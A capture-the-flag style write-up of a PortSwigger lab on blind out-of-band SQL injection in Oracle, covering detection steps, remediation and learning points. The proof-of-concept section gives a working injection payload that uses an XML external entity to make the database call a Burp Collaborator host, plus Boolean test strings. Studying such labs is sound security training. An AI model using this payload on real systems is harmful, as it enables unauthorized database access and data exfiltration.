# Blind SQL Injection with Out-of-Band Interaction

## Vulnerability Overview

**Vulnerability Type:** Blind SQL Injection (OOB)  
**Database:** Oracle  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Solved

The application uses a `TrackingId` cookie in a backend SQL query. The query executes asynchronously and does not affect the HTTP response. However, the database can be induced to perform an external DNS lookup.

The vulnerability was confirmed by triggering a DNS interaction with Burp Collaborator.

## Source & Sink Identification

**Source:** User-controlled `TrackingId` cookie.

```http
Cookie: TrackingId=someRandomValue
```

**Sink:** Backend SQL query executed by the Oracle database.

## Investigation & Detection Workflow

### 1. Identify Potential Injection Points

Inspect URL parameters, request body fields, cookies, and headers that may be incorporated into backend SQL queries.

In this lab, the `TrackingId` cookie was the injection point.

### 2. Perform Initial SQLi Checks

Test quote characters, Boolean conditions, error behavior, and response timing.

Compare conditions such as:

```sql
' AND 1=1--
```

```sql
' AND 1=2--
```

Response differences may indicate response-based or Boolean-based SQL injection.

### 3. Recognize Blind or Asynchronous Behavior

If the query executes but produces no visible response difference, investigate whether:

- The query result is not displayed.
- Errors are suppressed.
- The query executes asynchronously.
- The query does not influence the application response.

An unchanged response does not prove that the input is safe.

### 4. Identify the DBMS

OOB payloads are database-specific. Identify the database using error messages, SQL syntax, or other available fingerprints.

This lab uses Oracle functions such as `XMLTYPE()`, `EXTRACTVALUE()`, and `FROM dual`.

### 5. Prepare an OOB Channel

Generate a unique Burp Collaborator domain and use it as the external interaction endpoint.

### 6. Trigger and Verify the Interaction

Inject a database-specific payload that causes an external DNS lookup.

Send the request, poll Collaborator, and inspect the DNS interaction.

A successful callback confirms the external interaction. The HTTP response alone is not sufficient evidence.

## Vulnerable Code Analysis

The backend source code is not provided. The following represents the conceptual vulnerable query:

```sql
SELECT ... FROM ... WHERE tracking_id = '<USER_INPUT>';
```

The application incorporates untrusted cookie data into SQL syntax without safely parameterizing it.

## Proof of Concept (PoC)

**Injection Point:**

```http
TrackingId=INJECT_HERE
```

**One-line Payload:**

```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual--
```

Replace `BURP-COLLABORATOR-SUBDOMAIN` with a unique Burp Collaborator domain. URL-encode the payload as required by the request.

## Payload Breakdown

| Component | Purpose |
|---|---|
| `'` | Closes the original SQL string |
| `UNION SELECT` | Adds an injected query |
| `XMLTYPE()` | Parses the XML document |
| `EXTRACTVALUE()` | Evaluates an XPath expression |
| External parameter entity | References an external resource |
| `%remote;` | Invokes the external entity |
| Collaborator domain | Receives the DNS interaction |
| `FROM dual` | Oracle dummy table |
| `--` | Comments out the remaining SQL |

## Attack Flow

1. Identified the `TrackingId` cookie.
2. Investigated SQL injection behavior.
3. Recognized the asynchronous, blind query.
4. Identified Oracle-specific functionality.
5. Generated a Collaborator domain.
6. Injected the XML external entity payload.
7. Triggered a DNS lookup.
8. Observed the interaction in Collaborator.
9. Confirmed the OOB SQL injection.

## Impact

Depending on database privileges and network configuration, OOB SQL injection may allow an attacker to confirm SQL injection, trigger external connections, and potentially extract sensitive data through DNS or HTTP channels.

## Remediation

- Use parameterized queries.
- Avoid SQL string concatenation with untrusted input.
- Restrict unnecessary outbound DNS and HTTP traffic.
- Disable unsafe XML external entity processing.
- Apply least-privilege database permissions.

## Key Learning Points

- Blind SQLi may not produce visible response differences.
- Asynchronous execution can make response-based techniques ineffective.
- OOB interaction provides an alternative detection channel.
- Database-specific functions are required for OOB exploitation.
- A callback confirms external interaction, not automatically full data exposure.
